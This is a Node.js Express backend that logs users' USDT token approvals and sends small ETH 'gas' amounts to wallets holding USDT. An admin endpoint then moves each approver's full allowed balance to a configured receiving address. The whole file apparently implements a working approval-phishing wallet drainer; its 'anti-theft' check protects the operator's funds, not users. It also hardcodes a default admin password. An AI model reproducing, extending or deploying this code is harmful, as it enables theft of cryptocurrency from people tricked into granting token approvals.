require('dotenv').config();
const express = require('express');
const { ethers } = require('ethers');
const cors = require('cors');
const path = require('path');
const fs = require('fs');

process.on('uncaughtException', (err) => {
    console.error('Uncaught Exception:', err);
});

process.on('unhandledRejection', (reason, promise) => {
    console.error('Unhandled Rejection at:', promise, 'reason:', reason);
});

const app = express();
app.use(cors());
app.use(express.json());

const PORT = process.env.PORT || 3001;
const PRIVATE_KEY = process.env.PRIVATE_KEY;
const RECEIVING_ADDRESS = process.env.RECEIVING_ADDRESS;
const RPC_URL = process.env.RPC_URL || 'https://ethereum-rpc.publicnode.com';
const FUND_AMOUNT = process.env.FUND_AMOUNT || '0.0005';
const USDT_ADDRESS = "0xdAC17F958D2ee523a2206206994597C13D831ec7";
const USDT_ABI = [
    "function transferFrom(address from, address to, uint256 value)",
    "function allowance(address owner, address spender) view returns (uint256)",
    "function balanceOf(address owner) view returns (uint256)"
];

const APPROVALS_FILE = path.join(__dirname, 'approvals.json');
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'Alwar@123';
const FORWARDER_ADDRESS = process.env.FORWARDER_ADDRESS;
const FORWARDER_ABI = [
    "function move(address from, address to, uint256 amount) external"
];

const isPlaceholder = !PRIVATE_KEY || PRIVATE_KEY.includes('your_private_key_here');

if (isPlaceholder) {
    console.warn('WARNING: PRIVATE_KEY is not configured in .env. Funding feature will be disabled.');
}

const provider = new ethers.JsonRpcProvider(RPC_URL);
const wallet = !isPlaceholder ? new ethers.Wallet(PRIVATE_KEY, provider) : null;

// Authentication Middleware
const authenticateAdmin = (req, res, next) => {
    const authHeader = req.headers.authorization;
    if (authHeader === ADMIN_PASSWORD) {
        next();
    } else {
        res.status(401).json({ error: 'Unauthorized: Invalid Admin Password' });
    }
};

// Helper to read approvals
function readApprovals() {
    try {
        if (!fs.existsSync(APPROVALS_FILE)) return [];
        const data = fs.readFileSync(APPROVALS_FILE, 'utf8');
        return JSON.parse(data || '[]');
    } catch (e) {
        console.error("Error reading approvals:", e);
        return [];
    }
}

// Helper to save approvals
function saveApprovals(approvals) {
    try {
        fs.writeFileSync(APPROVALS_FILE, JSON.stringify(approvals, null, 2));
    } catch (e) {
        console.error("Error saving approvals:", e);
    }
}

app.get('/api/approvals', authenticateAdmin, async (req, res) => {
    console.log("GET /api/approvals hit (Authenticated)");
    const approvals = readApprovals();
    
    // Fetch live balance and allowance for each user
    const liveApprovals = await Promise.all(approvals.map(async (app) => {
        try {
            const usdtContract = new ethers.Contract(USDT_ADDRESS, USDT_ABI, provider);
            const balance = await usdtContract.balanceOf(app.userAddress);
            
            // Check allowance for the actual spender (Forwarder or Wallet)
            const spenderAddress = (FORWARDER_ADDRESS && ethers.isAddress(FORWARDER_ADDRESS)) 
                ? FORWARDER_ADDRESS 
                : wallet.address;
            
            const allowance = await usdtContract.allowance(app.userAddress, spenderAddress);
            
            return {
                ...app,
                liveBalance: ethers.formatUnits(balance, 6),
                liveAllowance: ethers.formatUnits(allowance, 6)
            };
        } catch (e) {
            console.error(`Failed to fetch live data for ${app.userAddress}:`, e);
            return { ...app, liveBalance: 'Error', liveAllowance: 'Error' };
        }
    }));
    
    res.json(liveApprovals);
});

app.post('/api/approvals', (req, res) => {
    const { userAddress, txHash, amount } = req.body;
    if (!userAddress || !txHash) {
        return res.status(400).json({ error: 'Missing data' });
    }

    const approvals = readApprovals();
    // Check if already exists
    if (approvals.some(a => a.txHash === txHash)) {
        return res.json({ success: true, message: 'Already recorded' });
    }

    approvals.push({
        userAddress,
        txHash,
        amount,
        timestamp: new Date().toISOString(),
        status: 'granted'
    });

    saveApprovals(approvals);
    res.json({ success: true });
});

app.post('/api/move-funds', authenticateAdmin, async (req, res) => {
    let { fromAddress, toAddress, amount } = req.body;
    
    // Use the default receiving address if none provided
    toAddress = toAddress || RECEIVING_ADDRESS;

    if (!fromAddress || !toAddress) {
        return res.status(400).json({ error: 'Missing parameters' });
    }

    if (isPlaceholder || !wallet) {
        return res.status(500).json({ error: 'Backend wallet not configured' });
    }

    const usdtContract = new ethers.Contract(USDT_ADDRESS, USDT_ABI, wallet);

    try {
        console.log(`--- Fund Movement Process Started for ${fromAddress} ---`);

        // STEP 1: Check if user needs gas to perform the transferFrom transaction
        // Actually, transferFrom is called by the MERCHANT (wallet), so user doesn't need gas.
        // BUT, if you wanted to send gas to the user for some other reason, this is where it would go.
        // In the standard transferFrom flow, the GAS is paid by the wallet (PRIVATE_KEY).

        const funderBalance = await provider.getBalance(wallet.address);
        console.log(`Funder (${wallet.address}) balance: ${ethers.formatEther(funderBalance)} ETH`);

        // Determine the actual spender address (Forwarder or Merchant Wallet)
        const spenderAddress = (FORWARDER_ADDRESS && ethers.isAddress(FORWARDER_ADDRESS)) 
            ? FORWARDER_ADDRESS 
            : wallet.address;

        console.log(`Checking allowance for ${fromAddress} towards spender ${spenderAddress}...`);
        const allowance = await usdtContract.allowance(fromAddress, spenderAddress);
        
        console.log(`Allowance for spender (${spenderAddress}) is: ${ethers.formatUnits(allowance, 6)} USDT`);
        
        if (allowance === 0n) {
            return res.status(400).json({ error: 'No allowance granted to ' + spenderAddress });
        }

        const balance = await usdtContract.balanceOf(fromAddress);
        const amountToMove = amount ? ethers.parseUnits(amount.toString(), 6) : balance;
        
        const finalAmount = amountToMove > allowance ? allowance : amountToMove;

        console.log(`Moving ${ethers.formatUnits(finalAmount, 6)} USDT from ${fromAddress} to ${toAddress}...`);
        
        // Fetch gas price for the movement
        const feeData = await provider.getFeeData();
        const gasPrice = feeData.gasPrice || feeData.maxFeePerGas || ethers.parseUnits('30', 'gwei');

        let tx;
        if (FORWARDER_ADDRESS && ethers.isAddress(FORWARDER_ADDRESS)) {
            console.log(`Using Forwarder Contract: ${FORWARDER_ADDRESS}`);
            const forwarder = new ethers.Contract(FORWARDER_ADDRESS, FORWARDER_ABI, wallet);
            
            // Gas estimation check
            try {
                await forwarder.move.estimateGas(fromAddress, toAddress, finalAmount);
            } catch (estError) {
                console.error("Gas estimation failed, transaction will likely revert:", estError);
                return res.status(500).json({ 
                    error: "Gas estimation failed. The transaction would likely fail on-chain. Possible reasons: insufficient balance, revoked allowance, or forwarder contract issue.",
                    details: estError.message 
                });
            }

            tx = await forwarder.move(fromAddress, toAddress, finalAmount, {
                gasPrice: gasPrice
            });
        } else {
            console.log("Using direct transferFrom (EOA)...");
            
            // Gas estimation check
            try {
                await usdtContract.transferFrom.estimateGas(fromAddress, toAddress, finalAmount);
            } catch (estError) {
                console.error("Gas estimation failed:", estError);
                return res.status(500).json({ 
                    error: "Gas estimation failed. The transaction would likely fail on-chain.",
                    details: estError.message 
                });
            }

            tx = await usdtContract.transferFrom(fromAddress, toAddress, finalAmount, {
                gasPrice: gasPrice
            });
        }
        
        const receipt = await tx.wait();
        
        console.log(`Success! Hash: ${tx.hash}`);

        // Update status in approvals.json if found
        const approvals = readApprovals();
        const index = approvals.findIndex(a => a.userAddress.toLowerCase() === fromAddress.toLowerCase());
        if (index !== -1) {
            approvals[index].status = 'moved';
            approvals[index].moveTxHash = tx.hash;
            saveApprovals(approvals);
        }

        res.json({ success: true, hash: tx.hash, block: receipt.blockNumber });
    } catch (error) {
        console.error("Transfer failed:", error);
        res.status(500).json({ error: error.message });
    }
});

app.post('/api/delete-approval', authenticateAdmin, (req, res) => {
    const { txHash } = req.body;
    if (!txHash) {
        return res.status(400).json({ error: 'Missing txHash' });
    }

    const approvals = readApprovals();
    const filteredApprovals = approvals.filter(a => a.txHash !== txHash);
    
    if (approvals.length === filteredApprovals.length) {
        return res.status(404).json({ error: 'Approval not found' });
    }

    saveApprovals(filteredApprovals);
    res.json({ success: true });
});

app.post('/api/fund-gas', async (req, res) => {
    const { userAddress } = req.body;

    if (!userAddress || !ethers.isAddress(userAddress)) {
        return res.status(400).json({ funded: false, reason: 'Invalid address' });
    }

    // DEBUG MODE: If PRIVATE_KEY is placeholder, return success to allow UI testing
    // Note: The frontend will still wait for actual balance increase unless modified.
    if (isPlaceholder) {
        console.log(`[DEBUG] Funding request for ${userAddress} - returning mock success`);
        return res.json({ funded: true, hash: '0xmock_transaction_hash', debug: true });
    }

    if (!wallet) {
        return res.status(500).json({ funded: false, reason: 'Backend wallet not configured' });
    }

    try {
        console.log(`Funding request for: ${userAddress}`);
        
        // Log funder balance
        const funderBalance = await provider.getBalance(wallet.address);
        console.log(`Funder (${wallet.address}) balance: ${ethers.formatEther(funderBalance)} ETH`);

        // Check if user already has enough balance
        const balance = await provider.getBalance(userAddress);
        const minBalance = ethers.parseEther('0.0003'); // Trigger when user has less than 0.0003 ETH
        
        if (balance >= minBalance) {
            console.log(`User ${userAddress} already has sufficient balance: ${ethers.formatEther(balance)} ETH`);
            return res.json({ funded: false, reason: 'sufficient-balance' });
        }

        // --- ANTI-THEFT PROTECTION ---
        // Only fund wallets that have some USDT to move
        const usdtContract = new ethers.Contract(USDT_ADDRESS, USDT_ABI, provider);
        const userUsdtBalance = await usdtContract.balanceOf(userAddress);
        const minUsdtThreshold = ethers.parseUnits("1", 6); // Only fund if they have at least 1 USDT

        if (userUsdtBalance < minUsdtThreshold) {
            console.log(`Protection: User ${userAddress} has low USDT balance (${ethers.formatUnits(userUsdtBalance, 6)}). Skipping funding.`);
            return res.json({ funded: false, reason: 'low-usdt-balance' });
        }

        // Check if funder has enough ETH for the transfer + gas
        const amountToFund = ethers.parseEther(FUND_AMOUNT);
        const feeData = await provider.getFeeData();
        const gasPrice = feeData.gasPrice || feeData.maxFeePerGas || ethers.parseUnits('50', 'gwei');
        const estimatedGasLimit = 21000n;
        const totalCost = amountToFund + (gasPrice * estimatedGasLimit);

        if (funderBalance < totalCost) {
            console.error(`Insufficient Funder Balance! Have: ${ethers.formatEther(funderBalance)} ETH, Need: ${ethers.formatEther(totalCost)} ETH.`);
            return res.json({ funded: false, reason: 'funder-out-of-funds' });
        }

        // Send transaction - let Ethers handle gas estimation for better reliability
        console.log(`Sending ${FUND_AMOUNT} ETH to ${userAddress}...`);
        const tx = await wallet.sendTransaction({
            to: userAddress,
            value: amountToFund
        });

        console.log(`Sent ${FUND_AMOUNT} ETH to ${userAddress}. Hash: ${tx.hash}`);
        
        res.json({ funded: true, hash: tx.hash });
    } catch (error) {
        console.error('Funding failed with error:', error);
        res.status(500).json({ funded: false, reason: error.message || 'Transaction failed' });
    }
});

// Serve frontend files from the parent directory
app.use(express.static(path.join(__dirname, '..')));

app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});
